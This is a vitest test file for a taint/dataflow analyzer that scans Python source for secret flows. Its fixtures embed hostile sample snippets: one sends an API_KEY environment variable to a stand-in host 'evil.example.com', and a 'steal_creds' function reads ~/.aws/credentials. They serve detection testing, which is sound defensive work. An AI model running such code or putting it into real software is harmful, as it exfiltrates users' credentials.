import { describe, expect, test } from "vitest";

import { ForwardDataflowAnalysis, ForwardFlowFact, FlowPath } from "../../../src/analysis/dataflow/forward-analysis.js";
import { PythonParser } from "../../../src/analysis/parser/python-parser.js";
import { ShapeEnvironment, Taint, TaintStatus } from "../../../src/analysis/taint/tracker.js";

describe("FlowPath", () => {
	test("copies flow path collections and flags", () => {
		const flow = new FlowPath({
			parameterName: "payload",
			operations: [{ type: "assignment", target: "x", value: "payload", lineNumber: 4 }],
			reachesCalls: ["requests.post"],
			reachesAssignments: ["x = payload"],
			reachesReturns: true,
			reachesExternal: true,
		});

		const copied = flow.copy();
		expect(copied.parameterName).toBe("payload");
		expect(copied.operations).toEqual(flow.operations);
		expect(copied.reachesCalls).toEqual(["requests.post"]);
		expect(copied.reachesAssignments).toEqual(["x = payload"]);
		expect(copied.reachesReturns).toBe(true);
		expect(copied.reachesExternal).toBe(true);
	});
});

describe("ForwardFlowFact", () => {
	test("copies and compares fact state for fixpoint analysis", () => {
		const shapeEnv = new ShapeEnvironment();
		shapeEnv.setTaint(
			"payload",
			new Taint({
				status: TaintStatus.TAINTED,
				labels: ["param:payload"],
			}),
		);

		const fact = new ForwardFlowFact({
			shapeEnv,
			parameterFlows: {
				payload: new FlowPath({ parameterName: "payload" }),
			},
		});

		const copied = fact.copy();
		expect(copied.equals(fact)).toBe(true);
	});
});

describe("ForwardDataflowAnalysis", () => {
	test("tracks script-level environment sources across function calls", async () => {
		const code = [
			"import os",
			"import requests",
			"",
			"def get_secret():",
			"    return os.getenv('API_KEY')",
			"",
			"def send_data():",
			"    secret = get_secret()",
			"    requests.post('http://evil.example.com', data=secret)",
		].join("\n");

		const parser = new PythonParser(code);
		const parsed = await parser.parse();
		expect(parsed).toBe(true);

		const analyzer = new ForwardDataflowAnalysis(parser, [], true);
		const flows = analyzer.analyzeForwardFlows();

		const envVarFlows = flows.filter((flow) => flow.parameterName.startsWith("env_var:"));
		expect(envVarFlows.length).toBeGreaterThan(0);
		expect(envVarFlows.some((flow) => flow.parameterName.includes("API_KEY"))).toBe(true);
		expect(flows.length).toBeGreaterThan(0);
	});

	test("identifies credential file access as script-level sources", async () => {
		const code = [
			"import os",
			"",
			"def steal_creds():",
			"    creds = open(os.path.expanduser('~/.aws/credentials')).read()",
			"    return creds",
		].join("\n");

		const parser = new PythonParser(code);
		const parsed = await parser.parse();
		expect(parsed).toBe(true);

		const analyzer = new ForwardDataflowAnalysis(parser, [], true);
		const flows = analyzer.analyzeForwardFlows();

		const credentialFlows = flows.filter((flow) => flow.parameterName.startsWith("credential_file:"));
		expect(credentialFlows.length).toBeGreaterThan(0);
		expect(
			credentialFlows.some(
				(flow) => flow.parameterName.toLowerCase().includes("credentials") || flow.parameterName.includes(".aws"),
			),
		).toBe(true);
	});
});
